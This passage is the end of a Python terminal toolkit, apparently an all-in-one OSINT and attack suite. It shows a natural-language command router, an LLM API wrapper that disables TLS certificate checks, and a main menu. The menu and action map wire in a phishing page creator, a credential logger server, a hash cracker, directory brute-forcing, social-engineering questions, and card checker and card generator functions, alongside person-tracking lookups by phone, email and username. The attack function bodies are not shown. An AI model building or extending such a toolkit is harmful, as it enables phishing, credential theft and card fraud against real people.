            tag(f"Auto-detected HASH → running Hash Cracker")
            hash_cracker(bare)
            return True
        if bare.startswith("http://") or bare.startswith("https://"):
            tag(f"Auto-detected URL → running Tech Detector + Headers")
            tech_detector(bare)
            http_headers(bare)
            return True

    # Compound commands: check email ..., find subdomains ...
    if verb in ("check", "find", "search", "run", "do", "get") and arg:
        subparts = arg.split(None, 1)
        subverb = subparts[0].lower() if subparts else ""
        subarg = subparts[1].strip() if len(subparts) > 1 else ""

        tool = AI_TOOL_MAP.get(subverb)
        if tool and subarg:
            tag(f"{subverb.title()} → {subarg}")
            tool(subarg)
            return True
        if "@" in subverb and "." in subverb.split("@")[-1]:
            tag(f"Email check → {subverb}")
            email_osint(subverb)
            return True
        if re.match(r'^\+?\d[\d\s\-\(\)]{7,}$', subverb):
            tag(f"Phone check → {subverb}")
            phone_osint(subverb)
            return True

    # Direct verb mapping
    tool = AI_TOOL_MAP.get(verb)
    if tool and arg:
        tag(f"{verb.title()} → {arg}")
        tool(arg)
        return True

    # Natural language regex
    patterns = [
        (r'(?:find|search)\s+(?:subdomains?|subs?)\s+(?:for\s+|on\s+|of\s+)?(.+)', lambda m: subdomain_finder(m)),
        (r'(?:port\s*scan|scan)\s+(?:ports?\s+)?(?:on\s+)?(.+)', lambda m: port_scanner(m)),
        (r'(?:look\s*up|lookup)\s+(?:whois\s+)?(?:domain\s+)?(.+)', lambda m: whois_lookup(m)),
        (r'(?:check|analyze)\s+(?:ip\s+)?(\d+\.\d+\.\d+\.\d+)', lambda m: ip_osint(m)),
        (r'(?:check|analyze)\s+(?:email\s+)?(.+@.+\..+)', lambda m: email_osint(m)),
        (r'(?:check|test)\s+(?:password\s+)?(.+)', lambda m: password_strength(m)),
        (r'(?:get|grab)\s+(?:headers?\s+)?(.+)', lambda m: http_headers(m)),
    ]

    for pattern, handler in patterns:
        match = re.match(pattern, cmd.lower())
        if match:
            tag(f"Natural language match → executing")
            handler(match.group(1).strip())
            return True

    return False


def dm_ai_api_call(prompt, history=None):
    cfg = load_ai_config()
    url = cfg.get("api_url", "").strip()
    key = cfg.get("api_key", "").strip()
    model = cfg.get("model", "gpt-3.5-turbo").strip()

    if not url:
        return None

    headers = {"Content-Type": "application/json"}
    if key:
        headers["Authorization"] = f"Bearer {key}"

    messages = [{"role": "system", "content": cfg.get("system_prompt", "")}]
    if history:
        for h in history[-10:]:
            messages.append(h)
    messages.append({"role": "user", "content": prompt})

    payload = {
        "messages": messages,
        "max_tokens": cfg.get("max_tokens", 2048),
        "temperature": cfg.get("temperature", 0.7),
    }
    if model:
        payload["model"] = model

    try:
        r = requests.post(url, json=payload, headers=headers, timeout=45, verify=False)
        if r.status_code == 200:
            data = r.json()
            if "choices" in data:
                return data["choices"][0].get("message", {}).get("content", "")
            if "output" in data:
                return data.get("output", "")
            if "response" in data:
                return data.get("response", "")
            if "content" in data:
                return data.get("content", "")
            return json.dumps(data, indent=2)[:500]
        else:
            error(f"API HTTP {r.status_code}: {r.text[:100]}")
            return None
    except Exception as e:
        error(f"API call failed: {e}")
        return None


def ai_settings():
    cfg = load_ai_config()
    header("DM AI — SETTINGS")
    print(f"  Current: {C.WHITE}{cfg.get('provider_label','DM AI')}{C.RESET}")
    print(f"  API URL:  {'Set' if cfg.get('api_url') else C.DIM + 'Not set' + C.RESET}")
    print(f"  API Key:  {'Set' if cfg.get('api_key') else C.DIM + 'Not set' + C.RESET}")
    print(f"  Model:    {cfg.get('model','auto')}\n")

    print(f"  {C.CYAN}1.{C.RESET} Set Provider Label")
    print(f"  {C.CYAN}2.{C.RESET} Set API URL")
    print(f"  {C.CYAN}3.{C.RESET} Set API Key")
    print(f"  {C.CYAN}4.{C.RESET} Set Model")
    print(f"  {C.CYAN}5.{C.RESET} Set Temperature")
    print(f"  {C.CYAN}6.{C.RESET} Set System Prompt")
    print(f"  {C.CYAN}7.{C.RESET} Test Connection")
    print(f"  {C.CYAN}8.{C.RESET} Reset to Defaults\n")

    c = input(f"  {C.WHITE}Select: {C.RESET}").strip()
    if c == "1":
        v = input(f"  Label: ").strip() or "DM AI"
        cfg["provider_label"] = v; save_ai_config(cfg)
    elif c == "2":
        v = input(f"  API URL: ").strip()
        if v: cfg["api_url"] = v; save_ai_config(cfg)
    elif c == "3":
        v = input(f"  API Key: ").strip()
        if v: cfg["api_key"] = v; save_ai_config(cfg)
    elif c == "4":
        v = input(f"  Model (e.g. gpt-4, gpt-3.5-turbo): ").strip()
        cfg["model"] = v; save_ai_config(cfg)
        success(f"Model set to: {v or 'auto'}")
    elif c == "5":
        try:
            v = float(input(f"  Temperature (0.0-1.0): ").strip())
            cfg["temperature"] = max(0.0, min(1.0, v)); save_ai_config(cfg)
        except: error("Invalid number")
    elif c == "6":
        v = input(f"  System prompt: ").strip()
        if v: cfg["system_prompt"] = v; save_ai_config(cfg)
    elif c == "7":
        info("Testing...")
        r = dm_ai_api_call("Say 'Connection OK' in exactly those words.")
        if r: success(f"Response: {r[:100]}")
        else: error("Test failed")
    elif c == "8":
        save_ai_config(dict(DEFAULT_AI_CONFIG))
        success("Reset to defaults")


# ═══════════════════════════════════════════════════════════════════
#  MAIN MENU
# ═══════════════════════════════════════════════════════════════════
def main_menu():
    while True:
        banner()

        print(f"\n  {C.CYAN}╔══════════════════════════════════════╗{C.RESET}")
        print(f"  {C.CYAN}║{C.RESET}      {C.BOLD}RECON & INFRASTRUCTURE{C.RESET}       {C.CYAN}║{C.RESET}")
        print(f"  {C.CYAN}╚══════════════════════════════════════╝{C.RESET}")
        print(f"  {C.WHITE} 1. Username OSINT{C.RESET}")
        print(f"  {C.WHITE} 4. IP Address OSINT{C.RESET}")
        print(f"  {C.WHITE} 5. DNS Lookup{C.RESET}")
        print(f"  {C.WHITE} 6. Subdomain Finder{C.RESET}")
        print(f"  {C.WHITE} 7. WHOIS Lookup{C.RESET}")
        print(f"  {C.WHITE}10. Port Scanner{C.RESET}")
        print(f"  {C.WHITE}11. SSL/TLS Checker{C.RESET}")
        print(f"  {C.WHITE}32. Reverse IP Lookup{C.RESET}")
        print(f"  {C.WHITE}33. Subdomain Takeover Checker{C.RESET}")
        print(f"  {C.WHITE}34. Directory Brute-Force{C.RESET}")

        print(f"\n  {C.BLUE}╔══════════════════════════════════════╗{C.RESET}")
        print(f"  {C.BLUE}║{C.RESET}        {C.BOLD}WEB & EMAIL TOOLS{C.RESET}          {C.BLUE}║{C.RESET}")
        print(f"  {C.BLUE}╚══════════════════════════════════════╝{C.RESET}")
        print(f"  {C.WHITE} 2. Email OSINT{C.RESET}")
        print(f"  {C.WHITE} 8. Social Media OSINT{C.RESET}")
        print(f"  {C.WHITE} 9. Image EXIF Extractor{C.RESET}")
        print(f"  {C.WHITE}12. Pastebin Search{C.RESET}")
        print(f"  {C.WHITE}13. Pastebin Leak Search{C.RESET}")
        print(f"  {C.WHITE}14. Data Breach Check{C.RESET}")
        print(f"  {C.WHITE}17. URL Expander{C.RESET}")
        print(f"  {C.WHITE}18. HTTP Headers{C.RESET}")
        print(f"  {C.WHITE}19. Email Validator{C.RESET}")
        print(f"  {C.WHITE}23. Website Tech Detector{C.RESET}")

        print(f"\n  {C.YELLOW}╔══════════════════════════════════════╗{C.RESET}")
        print(f"  {C.YELLOW}║{C.RESET}         {C.BOLD}LEAKS & SECURITY{C.RESET}          {C.YELLOW}║{C.RESET}")
        print(f"  {C.YELLOW}╚══════════════════════════════════════╝{C.RESET}")
        print(f"  {C.WHITE}15. Password Leak Check{C.RESET}")
        print(f"  {C.WHITE}16. Hash Cracker{C.RESET}")
        print(f"  {C.WHITE}21. Dark Web Mention Check{C.RESET}")
        print(f"  {C.WHITE}22. Password Strength{C.RESET}")

        print(f"\n  {C.GREEN}╔══════════════════════════════════════╗{C.RESET}")
        print(f"  {C.GREEN}║{C.RESET}        {C.BOLD}PHONE & PERSONAL OSINT{C.RESET}      {C.GREEN}║{C.RESET}")
        print(f"  {C.GREEN}╚══════════════════════════════════════╝{C.RESET}")
        print(f"  {C.WHITE} 3. Phone Number OSINT{C.RESET}")
        print(f"  {C.WHITE}20. Geo-IP Lookup{C.RESET}")
        print(f"  {C.WHITE}24. Social Eng Questions{C.RESET}")
        print(f"  {C.WHITE}25. WhatsApp Tools{C.RESET}")

        print(f"\n  {C.RED}╔══════════════════════════════════════╗{C.RESET}")
        print(f"  {C.RED}║{C.RESET}       {C.BOLD}PHISHING & ENGINEERING{C.RESET}      {C.RED}║{C.RESET}")
        print(f"  {C.RED}╚══════════════════════════════════════╝{C.RESET}")
        print(f"  {C.WHITE}26. Phishing Page Creator{C.RESET}")
        print(f"  {C.WHITE}27. Credential Logger Server{C.RESET}")

        print(f"\n  {C.MAGENTA}╔══════════════════════════════════════╗{C.RESET}")
        print(f"  {C.MAGENTA}║{C.RESET}       {C.BOLD}AI ASSISTANT{C.RESET}               {C.MAGENTA}║{C.RESET}")
        print(f"  {C.MAGENTA}╚══════════════════════════════════════╝{C.RESET}")
        print(f"  {C.WHITE}35. DM AI — Natural Language OSINT Engine{C.RESET}")

        print(f"\n  {C.WHITE} 0. Exit{C.RESET}")
        print(f"  {C.CYAN}{'─'*42}{C.RESET}")

        c = input(f"\n  {C.WHITE}Select [0-35]: {C.RESET}").strip()
        if c == "0":
            print(f"\n  {C.CYAN}Exiting...{C.RESET}\n"); sys.exit(0)

        actions = {
            "1": username_osint, "2": email_osint, "3": phone_osint,
            "4": ip_osint, "5": dns_lookup, "6": subdomain_finder,
            "7": whois_lookup, "8": social_media_osint, "9": image_meta_osint,
            "10": port_scanner, "11": ssl_checker, "12": pastebin_search,
            "13": pastebin_leak_search, "14": breach_check, "15": password_leak_check,
            "16": hash_cracker, "17": url_expand, "18": http_headers,
            "19": email_validator, "20": geo_ip_lookup, "21": dark_web_check,
            "22": password_strength, "23": tech_detector, "24": social_engineering_questions,
            "25": whatsapp_tools, "26": phishing_creator, "27": credential_logger,
            "28": card_checker, "29": generate_cards, "30": vin_decoder,
            "31": crypto_analysis, "32": reverse_ip, "33": takeover_checker,
            "34": dir_bruteforce, "35": dm_ai_assistant,
        }

        fn = actions.get(c)
        if fn:
            try:
                fn()
            except KeyboardInterrupt:
                print(f"\n  {C.YELLOW}Interrupted{C.RESET}")
            except Exception as e:
                error(f"Error: {e}")
            pause()
        else:
            error("Invalid"); time.sleep(0.5)


if __name__ == "__main__":
    if not HAS_REQUESTS:
        print(f"{C.RED}ERROR: pip install requests bs4 dnspython Pillow{C.RESET}")
        sys.exit(1)
    try:
        main_menu()
    except KeyboardInterrupt:
        print(f"\n\n  {C.CYAN}Goodbye.{C.RESET}\n")
